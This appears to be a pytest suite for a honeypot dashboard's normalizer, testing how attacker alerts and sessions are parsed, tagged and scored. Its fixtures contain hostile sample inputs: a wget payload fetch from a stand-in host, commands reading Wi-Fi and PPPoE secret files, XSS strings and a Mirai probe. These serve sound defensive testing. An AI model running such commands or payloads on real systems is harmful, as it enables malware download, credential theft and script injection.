"""services/normalizer.py: alerts, sessions, family map, store health, timeline, honeytokens."""

import json

import pytest

from services.normalizer import (
    build_ip_family_map,
    build_timeline_buckets,
    compute_session_store_health,
    extract_honeytoken_events,
    normalize_alert,
    normalize_session,
)

SHA = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"

ALERT_KEYS = {
    "id", "alert_id", "timestamp", "processed_at", "node_id", "event_type", "source_ip", "source_port",
    "target_port", "protocol", "session_id", "severity", "severity_rank", "score", "alert_reason",
    "recommendation", "technique", "technique_name", "tactic", "geo", "has_credentials", "honeytoken_hit",
    "tags", "credentials", "payload_details",
}
PAYLOAD_KEYS = {"command", "extracted_url", "http_method", "http_path", "http_user_agent", "raw_data", "sha256",
                "file_name"}
SESSION_KEYS = {
    "session_id", "source_ip", "target_port", "raw_samples", "protocol", "kind", "node_id", "start", "end",
    "duration_seconds", "duration_label", "login_attempts", "successful_login", "passwords", "commands",
    "downloads", "stages", "stage_count", "family_labels", "is_web_scanner", "honeytoken_hit", "tags",
    "alert_count", "max_severity", "max_severity_rank", "risk_score", "total_alert_score", "http_requests",
    "related_alerts",
}


def full_alert(**over):
    a = {
        "alert_id": "abc", "timestamp": "2026-12-20T10:00:00.000Z", "processed_at": "2026-12-20T10:00:01+00:00",
        "node_id": "ssh-01", "event_type": "command_exec", "source_ip": "45.142.120.11", "source_port": 40001,
        "target_port": 22, "protocol": "ssh", "session_id": "s1", "severity": "high", "score": 40,
        "alert_reason": "incercare de descarcare: http://198.51.100.7/x", "recommendation":
        "Blocheaza traficul de iesire neasteptat si monteaza /tmp cu noexec.", "technique": "T1105",
        "technique_name": "Ingress Tool Transfer", "geo": {"country": "RO", "city": "Iasi"},
        "credentials": None,
        "payload_details": {"command": "wget http://198.51.100.7/x", "extracted_url": "http://198.51.100.7/x"},
    }
    a.update(over)
    return a


# --- normalize_alert ---------------------------------------------------------------------------

def test_full_alert_shape_and_translation():
    al = normalize_alert(full_alert())
    assert set(al) == ALERT_KEYS
    assert set(al["payload_details"]) == PAYLOAD_KEYS
    assert al["protocol"] == "SSH" and al["severity"] == "HIGH" and al["severity_rank"] == 3
    assert al["alert_reason"] == "download attempt: http://198.51.100.7/x"
    assert al["recommendation"].startswith("Block unexpected outgoing traffic")
    assert al["tactic"] == "Command & Control"
    assert al["id"] == "abc" and al["score"] == 40
    assert "PAYLOAD_URL" in al["tags"] and al["credentials"] is None and not al["has_credentials"]
    json.dumps(al)  # serializable


@pytest.mark.parametrize("raw", [{}, {"alert_id": None, "payload_details": None, "credentials": None}])
def test_empty_and_null_alert(raw):
    al = normalize_alert(raw, index=7)
    assert set(al) == ALERT_KEYS
    assert al["id"].startswith("alrt-7-nosess-")
    assert al["source_ip"] == "0.0.0.0" and al["protocol"] == "UNKNOWN" and al["severity"] == "NONE"
    assert al["severity_rank"] == 0 and al["score"] == 0 and al["tags"] == [] and al["tactic"] is None
    assert al["alert_reason"] == "" and al["recommendation"] == "" and al["node_id"] == "gateway"
    assert all(v == "" for v in al["payload_details"].values())


def test_fully_null_alert():
    al = normalize_alert({k: None for k in full_alert()}, index=0)
    assert set(al) == ALERT_KEYS and al["severity"] == "NONE"


def test_partial_alert_unknown_technique():
    al = normalize_alert({"technique": "T0000", "severity": "bogus", "protocol": "TCP_RAW"})
    assert al["tactic"] == "Unmapped" and al["severity_rank"] == 0 and al["protocol"] == "TCP_RAW"


@pytest.mark.parametrize("value,expected", [
    (SHA, SHA),
    (SHA.upper(), SHA),
    ("  " + SHA + "\n", SHA),
    (SHA[:63], ""),
    (SHA + "0", ""),
    ("g" * 64, ""),
    ("z" + SHA[1:], ""),
    ("", ""),
    (None, ""),
    (12345, ""),
    (["x"], ""),
    ("<script>" + SHA[8:], ""),
])
def test_sha256_validation(value, expected):
    al = normalize_alert(full_alert(payload_details={"sha256": value}))
    assert al["payload_details"]["sha256"] == expected
    assert ("MALWARE_HASH" in al["tags"]) is bool(expected)


def test_file_name_kept_raw_and_capped():
    hostile = '<img src=x onerror="alert(1)">' + "A" * 2000
    al = normalize_alert(full_alert(payload_details={"file_name": hostile, "sha256": SHA}))
    # the backend never escapes (the front end does): it must pass the text through, only capped
    assert al["payload_details"]["file_name"] == hostile[:512]
    assert normalize_alert(full_alert(payload_details={"file_name": 7}))["payload_details"]["file_name"] == "7"


def test_payload_url_tag_only_with_url():
    assert "PAYLOAD_URL" in normalize_alert(full_alert())["tags"]
    assert "PAYLOAD_URL" not in normalize_alert(full_alert(payload_details={"command": "ls"}))["tags"]


@pytest.mark.parametrize("text", [
    "cat /etc/hostapd.conf", "cd /etc/ppp; cat chap-secrets", "grep wpa_passphrase /etc/*",
    "CAT /ETC/HOSTAPD.CONF",
])
def test_honeytoken_detection_in_command(text):
    al = normalize_alert(full_alert(payload_details={"command": text}))
    assert al["honeytoken_hit"] and "HONEYTOKEN" in al["tags"]
    assert extract_honeytoken_events([al]) == [al]


def test_honeytoken_detection_in_reason_and_path():
    reason = "login cu secret-momeala (parola PPPoE din chap-secrets): admin:Rp4tHx92kQ - cineva a citit fisierul inainte"
    al = normalize_alert(full_alert(alert_reason=reason, payload_details={}))
    assert al["honeytoken_hit"]
    assert al["alert_reason"].startswith("login with decoy secret (PPPoE password from chap-secrets)")
    assert al["alert_reason"].endswith(" - someone read the file first")
    web = normalize_alert(full_alert(protocol="HTTP", payload_details={"http_path": "/etc/hostapd.conf"}))
    assert web["honeytoken_hit"] and "WEB" in web["tags"]


def test_no_honeytoken_for_plain_commands():
    al = normalize_alert(full_alert(payload_details={"command": "uname -a"}, alert_reason="afla ce sistem e (uname)"))
    assert not al["honeytoken_hit"] and extract_honeytoken_events([al]) == []


def test_mirai_and_miner_tags():
    m = normalize_alert(full_alert(payload_details={"command": "/bin/busybox ECCHI"}))
    assert "MIRAI" in m["tags"]
    c = normalize_alert(full_alert(payload_details={"command": "nproc; free -m"}))
    assert "CRYPTOMINER" in c["tags"]


def test_credentials_vs_raw_data_separation():
    al = normalize_alert(full_alert(
        protocol="HTTP", event_type="login_attempt",
        credentials={"username": "admin", "password": "s3cret", "success": True},
        payload_details={"raw_data": "user=admin&pass=s3cret", "http_path": "/login.cgi", "http_method": "POST"}))
    assert al["credentials"] == {"username": "admin", "password": "s3cret", "success": True}
    assert al["has_credentials"] and "AUTH_OK" in al["tags"]
    assert al["payload_details"]["raw_data"] == "user=admin&pass=s3cret"
    assert "password" not in al["payload_details"] and "username" not in al["payload_details"]


def test_credentials_without_user_or_password_are_dropped():
    al = normalize_alert(full_alert(credentials={"username": "", "password": "", "success": True}))
    assert al["credentials"] is None and not al["has_credentials"]
    assert "AUTH_OK" in al["tags"]  # the success flag still counts


def test_password_only_credentials():
    al = normalize_alert(full_alert(credentials={"password": "x"}))
    assert al["credentials"] == {"username": "", "password": "x", "success": False}


def test_hostile_strings_pass_through_unchanged():
    evil = "<script>alert('x')</script>\u202e\x1b[31m" + "\U0001F4A3" * 3
    al = normalize_alert(full_alert(
        alert_reason=evil, node_id=evil,
        credentials={"username": evil, "password": evil},
        payload_details={"command": evil, "http_user_agent": evil, "http_path": evil, "raw_data": evil}))
    assert al["alert_reason"] == evil  # unknown text is not touched
    assert al["credentials"]["username"] == evil and al["payload_details"]["command"] == evil
    json.dumps(al, ensure_ascii=False)


def test_huge_strings():
    big = "A" * 1_000_000
    al = normalize_alert(full_alert(payload_details={"command": big, "raw_data": big}))
    assert len(al["payload_details"]["command"]) == 1_000_000


@pytest.mark.parametrize("over", [
    {"score": "17"}, {"score": 17.9}, {"score": None}, {"protocol": "http"},
    {"severity": None}, {"source_port": "x"}, {"geo": "not-a-dict"}, {"technique": None},
])
def test_wrong_types_do_not_crash(over):
    al = normalize_alert(full_alert(**over))
    assert set(al) == ALERT_KEYS


# --- family map ----------------------------------------------------------------------------------

def test_family_map():
    fams = [{"label": "scanner web", "ips": ["1.1.1.1", "2.2.2.2"]},
            {"label": "scanner web", "ips": ["1.1.1.1"]},
            {"label": None, "ips": ["3.3.3.3"]},
            {"label": "x", "ips": None}]
    m = build_ip_family_map(fams)
    assert m == {"1.1.1.1": ["scanner web"], "2.2.2.2": ["scanner web"], "3.3.3.3": ["unknown family"]}
    assert build_ip_family_map(None) == {} and build_ip_family_map([]) == {}


# --- normalize_session ---------------------------------------------------------------------------

def test_full_interactive_session():
    s = {
        "session_id": "s1", "source_ip": "45.142.120.11", "protocol": "ssh", "node_id": "ssh-01",
        "start": "2026-12-20T10:00:00Z", "end": "2026-12-20T10:00:14Z", "duration_seconds": 14.0,
        "login_attempts": 3, "successful_login": "root:123456", "passwords": ["a", "123456"],
        "commands": ["cat /etc/hostapd.conf", "wget http://x/y"], "downloads": ["http://x/y"],
        "stages": ["conectare", "incercare login", "login reusit", "comenzi", "descarcare", "persistenta"],
    }
    alerts = [normalize_alert(full_alert(severity="CRITICAL", score=45, session_id="s1")),
              normalize_alert(full_alert(severity="LOW", score=5, session_id="s1"))]
    out = normalize_session(s, {"45.142.120.11": ["botnet IoT (tip Mirai)"]}, {"s1": alerts})
    assert set(out) == SESSION_KEYS
    assert out["protocol"] == "SSH" and out["kind"] == "interactive" and out["duration_label"] == "14.0s"
    assert out["max_severity"] == "CRITICAL" and out["max_severity_rank"] == 4 and out["total_alert_score"] == 50
    assert out["alert_count"] == 2 and out["family_labels"] == ["IoT botnet (Mirai-like)"]
    assert {"COMPROMISED_AUTH", "MALWARE_FETCH", "PERSISTENCE", "HONEYTOKEN"} <= set(out["tags"])
    assert out["stage_count"] == 6 and 0 < out["risk_score"] <= 100
    assert out["target_port"] == 22


def test_empty_session():
    out = normalize_session({})
    assert set(out) == SESSION_KEYS
    assert out["source_ip"] == "0.0.0.0" and out["protocol"] == "UNKNOWN" and out["kind"] == "raw"
    assert out["duration_label"] == "ACTIVE" and out["risk_score"] == 0 and out["tags"] == []
    assert out["target_port"] is None and out["raw_samples"] == []


def test_null_session_fields():
    keys = ["session_id", "source_ip", "protocol", "commands", "downloads", "passwords", "stages",
            "duration_seconds", "login_attempts", "successful_login", "start", "end", "raw_data", "target_port"]
    out = normalize_session({k: None for k in keys}, None, None)
    assert set(out) == SESSION_KEYS and out["login_attempts"] == 0


@pytest.mark.parametrize("duration,label", [(None, "HTTP/1-REQ"), (0, "HTTP/1-REQ"), (3.25, "3.2s (KA)")])
def test_http_session_without_start_end(duration, label):
    s = {"session_id": "h1", "source_ip": "156.96.1.2", "protocol": "HTTP", "duration_seconds": duration}
    al = normalize_alert(full_alert(protocol="HTTP", session_id="h1", credentials={"username": "a", "password": "b"},
                                    payload_details={"http_method": "GET", "http_path": "/.env",
                                                     "http_user_agent": "zgrab", "raw_data": "x=1"}))
    out = normalize_session(s, {}, {"h1": [al]})
    assert out["start"] == "" and out["end"] == "" and out["kind"] == "http" and out["duration_label"] == label
    assert out["is_web_scanner"] and "SCANNER_WEB" in out["tags"]
    req = out["http_requests"][0]
    assert req["method"] == "GET" and req["path"] == "/.env" and req["user_agent"] == "zgrab"
    assert req["credentials"]["username"] == "a" and req["raw_data"] == "x=1"


def test_tarpit_session_target_port_and_raw_samples():
    a1 = normalize_alert(full_alert(protocol="TCP_RAW", session_id="t1", target_port=7547,
                                    payload_details={"raw_data": "POST /UD/act?1"}))
    a2 = normalize_alert(full_alert(protocol="TCP_RAW", session_id="t1", target_port=7547,
                                    payload_details={"raw_data": "POST /UD/act?1"}))
    s = {"session_id": "t1", "source_ip": "61.177.172.1", "protocol": "TCP_RAW", "duration_seconds": 0.0,
         "raw_data": ["\\x16\\x03", "", 5, None] + [f"s{i}" for i in range(10)]}
    out = normalize_session(s, {}, {"t1": [a1, a2]})
    assert out["kind"] == "raw" and out["target_port"] == 7547 and out["duration_label"] == "0.0s"
    assert out["raw_samples"][:2] == ["POST /UD/act?1", "\\x16\\x03"]  # de-duplicated, strings only
    assert len(out["raw_samples"]) == 5


def test_tarpit_summary_port_wins_over_alert_port():
    al = normalize_alert(full_alert(protocol="TCP_RAW", session_id="t2", target_port=7547))
    out = normalize_session({"session_id": "t2", "protocol": "TCP_RAW", "target_port": 2323}, {}, {"t2": [al]})
    assert out["target_port"] == 2323


def test_risk_score_capped():
    s = {"session_id": "x", "commands": ["c"] * 100, "downloads": ["d"] * 10, "stages": ["a"] * 6}
    assert normalize_session(s)["risk_score"] == 100


# --- session store health / timeline -------------------------------------------------------------

def test_store_health_empty_and_pressure_levels():
    h = compute_session_store_health(0, [])
    assert h["pressure"] == "NOMINAL" and h["http_share_pct"] == 0.0 and h["sample_size"] == 0
    http = [{"protocol": "HTTP"}] * 9 + [{"protocol": "SSH"}]
    assert compute_session_store_health(600, http)["pressure"] == "CRITICAL"
    assert compute_session_store_health(1000, [{"protocol": "SSH"}])["pressure"] == "ELEVATED"
    full = compute_session_store_health(5000, http)
    assert full["saturation_pct"] == 100.0 and full["eviction_risk"]
    assert compute_session_store_health(1, [{"protocol": None}])["by_protocol"] == {"UNKNOWN": 1}


def test_timeline_buckets():
    assert build_timeline_buckets([]) == {"buckets": [], "protocols": ["SSH", "TELNET", "FTP", "HTTP"],
                                          "span_seconds": 0}
    alerts = [
        {"timestamp": "2026-12-20T10:00:00Z", "protocol": "SSH", "severity": "CRITICAL"},
        {"timestamp": "2026-12-20T10:30:00+00:00", "protocol": "TCP_RAW", "severity": "HIGH"},
        {"timestamp": "2026-12-20T11:00:00", "protocol": "HTTP", "severity": "LOW"},
        {"timestamp": "not a date", "protocol": "SSH"},
        {"timestamp": "", "protocol": "SSH"},
    ]
    tl = build_timeline_buckets(alerts, bucket_count=12)
    assert len(tl["buckets"]) == 12 and tl["span_seconds"] == 3600.0
    assert sum(b["total"] for b in tl["buckets"]) == 3
    assert sum(b["OTHER"] for b in tl["buckets"]) == 1
    assert tl["buckets"][0]["CRITICAL"] == 1 and tl["buckets"][-1]["HTTP"] == 1


def test_timeline_single_alert_has_minimum_span():
    tl = build_timeline_buckets([{"timestamp": "2026-12-20T10:00:00Z", "protocol": "FTP"}], bucket_count=6)
    assert tl["span_seconds"] == 60.0 and tl["buckets"][0]["FTP"] == 1
